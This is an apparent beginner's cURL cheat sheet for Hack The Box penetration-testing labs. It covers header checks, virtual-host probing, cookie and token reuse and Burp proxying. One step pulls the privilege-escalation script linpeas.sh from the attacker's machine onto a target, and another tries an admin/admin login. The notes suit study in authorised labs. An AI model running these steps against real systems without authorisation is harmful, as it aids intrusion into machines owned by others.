# cURL Cheat Sheet (Super Easy Notes)

## Simple Placeholder Guide

* `<TARGET_IP>` : Target IP or domain (example: `10.129.201.101`).
* `<YOUR_IP>` : Your Kali Linux VPN IP (example: `10.10.14.12`).
* `<FILE_NAME>` : File to download (example: `linpeas.sh`).
* `<TOKEN>` : API / JWT token string.

---

## Top 5 Flags to Remember First
* `-k` : Ignore SSL / HTTPS errors (best for HTB labs).
* `-i` : Show headers + page content.
* `-L` : Follow redirects automatically.
* `-s` : Silent mode (hides loading bar, best with `grep`).
* `-O` : Download a file with its original name.

*(Other useful flags: `-I` headers only | `-v` debug details | `-X` method like POST | `-d` send data | `-H` add header | `-c` save cookie | `-b` send cookie | `-o` save with custom name | `-x` proxy like Burp)*

---

## 1. Quick Website Check (Headers + Redirects)
* **Use Case:** Check server info, cookies, and where the page redirects.
* **Command:**
  ```bash
  curl -k -i -L https://<TARGET_IP>
  ```
* **Example:**
  ```bash
  curl -k -i -L [https://10.129.201.101](https://10.129.201.101)
  ```

---

## 2. Search for Versions or Hidden Words
* **Use Case:** Hide the loading bar and search the page code for words like `version` or `admin`.
* **Command:**
  ```bash
  curl -k -L -s https://<TARGET_IP> | grep -i -E "version|rconfig|admin"
  ```
* **Example:**
  ```bash
  curl -k -L -s [https://10.129.201.101](https://10.129.201.101) | grep -i -E "version|rconfig|admin"
  ```

---

## 3. Check Hidden Websites (Virtual Hosts)
* **Use Case:** Test another domain on the same IP without editing `/etc/hosts`.
* **Command:**
  ```bash
  curl -k -s -H "Host: admin.target.htb" http://<TARGET_IP>
  ```
* **Example:**
  ```bash
  curl -k -s -H "Host: admin.target.htb" [http://10.129.201.101](http://10.129.201.101)
  ```

---

## 4. Download a File to the Target
* **Use Case:** Download a tool (like `linpeas.sh`) from your Kali machine to the target.
* **Command:**
  ```bash
  curl -k -O http://<YOUR_IP>/<FILE_NAME>
  ```
* **Example:**
  ```bash
  curl -k -O [http://10.10.14.12/linpeas.sh](http://10.10.14.12/linpeas.sh)
  ```

---

## 5. Send a Login Request (POST) & Save Cookie
* **Use Case:** Test a login form and save the login cookie to `cookies.txt`.
* **Command:**
  ```bash
  curl -k -i -X POST https://<TARGET_IP>/login.php -d "user=admin&pass=admin" -c cookies.txt
  ```
* **Example:**
  ```bash
  curl -k -i -X POST [https://10.129.201.101/login.php](https://10.129.201.101/login.php) -d "user=admin&pass=admin" -c cookies.txt
  ```

---

## 6. Open a Page Using a Saved Cookie or Token
* **Use Case:** Access logged-in pages or APIs using a saved cookie file or token.
* **Command:**
  ```bash
  curl -k -s -b cookies.txt https://<TARGET_IP>/dashboard.php
  curl -k -s -H "Authorization: Bearer <TOKEN>" https://<TARGET_IP>/api/users
  ```
* **Example:**
  ```bash
  curl -k -s -b cookies.txt [https://10.129.201.101/dashboard.php](https://10.129.201.101/dashboard.php)
  curl -k -s -H "Authorization: Bearer eyJhbGciOi..." [https://10.129.201.101/api/users](https://10.129.201.101/api/users)
  ```

---

## 7. Send Request Through Burp Suite
* **Use Case:** Catch the `curl` request inside Burp Suite to inspect or debug it.
* **Command:**
  ```bash
  curl -k -v -x [http://127.0.0.1:8080](http://127.0.0.1:8080) https://<TARGET_IP>/api/test
  ```
* **Example:**
  ```bash
  curl -k -v -x [http://127.0.0.1:8080](http://127.0.0.1:8080) [https://10.129.201.101/api/test](https://10.129.201.101/api/test)
  ```
